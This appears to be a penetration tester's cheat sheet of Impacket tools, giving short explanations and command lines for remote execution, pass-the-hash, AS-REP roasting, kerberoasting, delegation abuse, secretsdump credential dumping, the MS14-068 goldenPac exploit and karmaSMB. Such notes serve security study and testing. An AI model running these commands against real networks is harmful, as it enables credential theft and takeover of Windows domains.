# Impacket

<https://github.com/SecureAuthCorp/impacket>

## atexec

- Executes a command on the target via Task Scheduler Service
- Can pass the hash if don't have password

```
python3 atexec.py domain\user@host command
```

## dcomexec

- creates a semi-interactive shell 
- the victim will see cmd prompts or other programs pop up in their session 
  - not the best to use as a result
- can use put and get to upload and download files
- Can add an optional command to the end which won't return interactive shell just execute command 

```
python3 dcomexec.py domain\user@host {command}
```

## dpapi

- notes here

## esentutl

- Allows you to extract tables from an ntds.dit file 

- To extract the hash datatable using in a way to minimize space used, run: 

  ```
  esentutl.py /path/to/ntds.dit export -table datatable | grep -E "ATTk590689|ATTm3|ATTm590045|ATTr589970|ATTk589914|ATTk589879|ATTk589984|ATTk589918" > output
  ```

- impdump can be used to extract the hashes

- <https://github.com/HarmJ0y/ImpDump> 

## GetADUsers

- Enumerates the users on a domain 

- Need valid credentials

  ```
  python3 GetADUsers.py -all domain\User -dc-ip ip 
  ```

  

## GetArch

- Gets the target's architecture

```
python3 getArch.py -target ip
```

## GetNPUsers

- Queries target domain for user's that have the 'Do not require Kerberos preauthentication' set 
- Exports the TGTs for cracking 
- Can pass the hash as auth
- Use -no-pass when query a single user othersiws a badpwdcount will be added to the user 

```
#Get TGT for specific user
python3 GetNPUsers.py domain\user -no-pass
#Get list of users with UF_DONT_REQUIRE_PREAUTH set (needs a user password)
python3 GetNPUsers.py domain\user:password 
#Request TGTs for all users
python3 GetNPUsers.py domain\user:passwodd -request -outputfile out.txt -format hashcat
```

## getPac

- Returns the targetUser's PAC
- Can use pass the hash

```
getPac.py -targetuser USER domain/username:password 
```

## getST

- Allows you to request a service ticket and save it as ccache
- Can be used with pas the hash 

```
python3 getST.py -hashes lm:nt -spn cifs/dc.fqdn domain/username
```

- If the account has constrained delegation you can use -impersonate to request the ticket on behalf of another user
- Allows you to impersonate a user, get the TGT and then save it in ccache
  - https://dirkjanm.io/worst-of-both-worlds-ntlm-relaying-and-kerberos-delegation/> 
- This will impersonate the username (targt domain adminsetc) and have admin access on the DC

```
python3 getST.py -spn cifs/dc.fqdn domain\machin\share -impersonate username
```

- Can only impersonate the user on the DC, then use the ticket

```
export KRB5CCNAME=ticket.ccache
secretsdump.py -k -no-pass dc.fqdn
```

## getTGT

- Requests a TGT and saves it as ccache
  - over pass the hash attack
- Can be used with pass the hash

```
python3 getTGT.py -hashes lm:nt domain/username 
```

- Post exploitation

```
KRB5CCNAME=user.ccache klist
python3 secretsdump.py -k -no-pass -dc.fqdn
```

## GetUserSPN (kerberoast)

- Performs SPN Listing
- Requires valid domain credentials 
- Retrieves service account hashes in JTR format
- Can use pass the hash or a kerberos ticket previously compromised

```
python3 GetUserSPNs.py -request -dc-ip ip domain/user
```

- Then try and crack the tickets 

## goldenPac

- MS14-068 exploit
- Works against DC  <= Windows 2008R2 
- Requires a valid domain account 
- Saves the golden ticket and returns a psexec session

```
python3 goldenPac.py -dc-ip ip domain/username:password@hostname
```

## ifmap

- Scans for listening DCERPC interfaces
- Try's to bind to each interface and reports if the interface is listed and/or listening 

```
python3 ifmap.py host ip
```

## karmaSMB

- Answers a file read request with a predefined file based on the extension asked
- need to have a config file

```
bat = /tmp/batchfile
com = /tmp/comfile
exe = /tmp/exefule
```

- SMB2
  - If 2 different file names are requested at the same share, the first one will work, the second only if the request is performed right away
- Could be used to get authentication requests and then code execution
  - send users false logon.bat etc 
- Can be used as part of MS15-011 exploit 

## lookupsid

- Can be used with pth
- enumerates users and sids 

```
python3 lookupsid.py -target-ip ip user:password 
```

## mimikatz

- can be used with pth
- You have to have mimikatz  running on the target machine 
  - <https://github.com/SecureAuthCorp/impacket/issues/428>
- within mimikatz on the target:

```
mimikatz # rpc::server
```

- From attacker laptop:

```
python3 mimikatz/py domain/user@ip
```

- You then get a mimikatz shell from which you can execute mimi commands

## mqtt_check

- add notes here 

## msqlclient

- can be used with PTH
- Use -windows-auth for windows auth 
- interactive SQL client for mssql

```
python3 mssqlclient.py -p port domain/username:password@target 
```

- Once the command prompt returns can execute SQL commands

- SQL> SELECT name FROM master.dbo.sysdatabases 

## mssqlinstance

- queries remote host for MSSQL instances

```
python3 mssqlinstance.py target
```

## netview

- retruns a list of sessions opened at the target hos
- You have to be able to resolve the domain machiens netbios names 
- Can query the whole domain:

```
python3 netview.py -target ip domain/username 
```

- Or just a single machine:

```
python3 netview.py -target ip username 
```

